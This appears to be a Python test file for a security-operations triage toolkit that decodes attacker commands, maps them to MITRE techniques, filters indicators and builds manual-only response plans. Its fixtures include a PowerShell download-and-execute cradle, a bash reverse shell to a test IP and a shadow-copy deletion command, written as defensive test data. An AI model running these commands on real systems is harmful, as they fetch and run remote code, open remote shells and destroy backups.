import base64
import io
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from connectors_ro import CrossSourceClient, ReadOnlyViolation, correlate_gaps
from forensics_ti import analyze_state, enrich_iocs, is_public_domain, is_public_ip
from hunting import run_hunt
from inc_console import parse
from response_plan import build_response_plan
from soc_console_tools import Stats, handle
from tier3_triage import enrich_case


class Tier3Tests(unittest.TestCase):
    def test_powershell_decode_and_opsec_filter(self):
        script = "IEX (New-Object Net.WebClient).DownloadString('http://93.184.216.34/a.ps1'); # 10.20.30.40"
        b64 = base64.b64encode(script.encode("utf-16le")).decode("ascii")
        state = {
            "anchors": [{
                "host": "win-01",
                "user": "alice",
                "cmd": f"powershell.exe -enc {b64}",
                "src": "10.0.0.5",
                "dst": "192.168.1.20",
            }],
            "context": {},
        }
        res = analyze_state(state, whitelist={"93.184.216.99"})
        self.assertEqual(len(res["decoded_payloads"]), 1)
        self.assertIn("DownloadString", res["decoded_payloads"][0]["decoded"])
        techs = {t["technique"] for t in res["mitre_techniques"]}
        self.assertIn("T1059.001", techs)
        self.assertIn("T1105", techs)
        iocs = {i["value"] for i in res["public_iocs"]}
        self.assertIn("93.184.216.34", iocs)
        self.assertNotIn("net.webclient", iocs)
        self.assertNotIn("10.20.30.40", iocs)
        self.assertNotIn("10.0.0.5", iocs)
        self.assertNotIn("192.168.1.20", iocs)

    def test_opsec_never_queries_private_or_internal_domains(self):
        self.assertFalse(is_public_ip("10.1.2.3"))
        self.assertFalse(is_public_ip("192.168.1.1"))
        self.assertFalse(is_public_ip("203.0.113.55"))  # TEST-NET-3 non-global
        self.assertFalse(is_public_domain("dc01.corp.local"))
        self.assertFalse(is_public_domain("files.example.invalid"))
        self.assertTrue(is_public_ip("93.184.216.34"))

        called = []
        with tempfile.TemporaryDirectory() as d:
            kdir = Path(d) / "knowledge"
            kdir.mkdir()
            (kdir / "local_ti.json").write_text(json.dumps({"93.184.216.34": {"verdict": "malicious", "note": "C2"}}), encoding="utf-8")
            out = enrich_iocs(
                [{"type": "ip", "value": "10.0.0.1"}, {"type": "ip", "value": "93.184.216.34"}],
                enable_vt=True,
                mock=False,
                root=Path(d),
                vt_fn=lambda ioc, k: called.append(ioc["value"]) or {"source": "virustotal", "status": "ok", "verdict": "clean"},
            )
        self.assertEqual([x["value"] for x in out], ["93.184.216.34"])
        self.assertEqual(out[0]["findings"][0]["source"], "local_ti")
        self.assertEqual(called, [])  # no VT_API_KEY in env -> not called

    def test_connectors_enforce_readonly_and_whitelist(self):
        with self.assertRaises(ReadOnlyViolation):
            CrossSourceClient("edr", "https://edr.local", "Authorization", "Bearer x", {
                "bad": {"method": "DELETE", "path": "/api/hosts/{host}"}
            })
        with self.assertRaises(ReadOnlyViolation):
            CrossSourceClient("edr", "https://edr.local", "Authorization", "Bearer x", {
                "bad_post": {"method": "POST", "path": "/api/isolate"}
            })

        c = CrossSourceClient("edr", "https://edr.local", "Authorization", "Bearer x", {
            "host_info": {"method": "GET", "path": "/api/hosts/{host}", "query": ["detail"]},
            "search": {"method": "POST", "readonly_search": True, "path": "/api/search", "query": ["host"]},
        })
        with self.assertRaises(ReadOnlyViolation):
            c.call("unknown_op")
        with self.assertRaises(ReadOnlyViolation):
            c.call("host_info", host="../etc/passwd")
        with self.assertRaises(ReadOnlyViolation):
            c.call("host_info", host="srv-01", injected="1")

        class FakeResp(io.BytesIO):
            def __enter__(self): return self
            def __exit__(self, *a): pass

        got = c.call("search", opener=lambda req, **kw: FakeResp(b'{"hits": 2}'), host="srv-01")
        self.assertEqual(got, {"hits": 2})

        state = {"anchors": [{"host": "srv-01", "src": "10.0.0.2"}], "incident": {"key": "INC-9"}}
        res = correlate_gaps(state, enabled=True, clients={"edr": type("C", (), {
            "ops": {"host_info": {}},
            "call": lambda self, op, **kw: {"isolated": False},
        })()})
        self.assertTrue(res["enabled"])
        self.assertEqual(res["sources"]["edr"]["host_info"], {"isolated": False})

    def test_hunting_mock_and_suppression(self):
        res = run_hunt(hours=24, pack="all", mock=True)
        self.assertEqual(res["mode"], "MOCK")
        self.assertGreaterEqual(len(res["leads"]), 2)
        hunt_ids = {l["hunt_id"] for l in res["leads"]}
        self.assertIn("HUNT-01", hunt_ids)
        self.assertIn("HUNT-04", hunt_ids)

        class SafeClient:
            def search_events_window(self, pdql, start, end, limit=50):
                return [{"time": "2026-12-26T00:00:00Z", "event_src": {"host": "exch-01"},
                         "object": {"process": {"cmdline": "MSExchangeHMWorker.exe -workerListening", "parent": {"cmdline": "MSExchangeHMHost.exe"}}}}]
        suppressed = run_hunt(hours=1, pack="windows", mock=False, client=SafeClient())
        self.assertEqual(suppressed["leads"], [])

    def test_response_plan_manual_only_and_shared_account_guard(self):
        state = {
            "incident": {"key": "INC-77", "severity": "High"},
            "anchors": [{"host": "app-01", "user": "svc_ops", "cmd": "bash -i >& /dev/tcp/203.0.113.55/4444 0>&1"}],
            "platforms": ["Linux"],
            "outstanding": [],
        }
        forensics = analyze_state(state)
        plan = build_response_plan(state, forensics, [{"type": "ip", "value": "203.0.113.55", "findings": [{"source": "local_ti", "verdict": "malicious"}]}])
        self.assertEqual(plan["execution"], "MANUAL_ONLY")
        self.assertFalse(plan["eligible_for_auto_close"])
        self.assertEqual(plan["urgency"], "IMMEDIATE_REVIEW")
        steps = {a["step"] for a in plan["actions"]}
        self.assertIn("host_isolation", steps)
        self.assertIn("identity_verification_before_lock", steps)
        self.assertIn("ioc_blocking", steps)

    def test_console_and_cli_tier3(self):
        st = {
            "target": "INC-88",
            "incident": {"key": "INC-88", "name": "UC_Test", "severity": "High"},
            "anchors": [{"host": "win-02", "user": "bob", "cmd": "vssadmin delete shadows /all /quiet"}],
            "platforms": ["Windows"],
            "context": {},
            "stage": "complete",
            "mock": True,
        }
        out_f = handle("forensics", [st], Stats(), parse, True)
        self.assertIn("T1562", out_f)
        out_p = handle("plan", [st], Stats(), parse, True)
        self.assertIn("MANUAL_ONLY", out_p)

        root = Path(__file__).resolve().parent
        p1 = subprocess.run([sys.executable, "-B", str(root / "tier3_triage.py"), "16", "--mock"],
                            capture_output=True, encoding="utf-8", timeout=15, check=True)
        obj1 = json.loads(p1.stdout.strip())
        self.assertIn("tier3", obj1)
        self.assertEqual(obj1["tier3"]["response_plan"]["execution"], "MANUAL_ONLY")

        p2 = subprocess.run([sys.executable, "-B", str(root / "codex_trace.py"), "15", "--mock", "--tier3"],
                            capture_output=True, encoding="utf-8", timeout=15, check=True)
        obj2 = json.loads(p2.stdout.strip())
        self.assertIn("tier3", obj2)


if __name__ == "__main__":
    unittest.main()
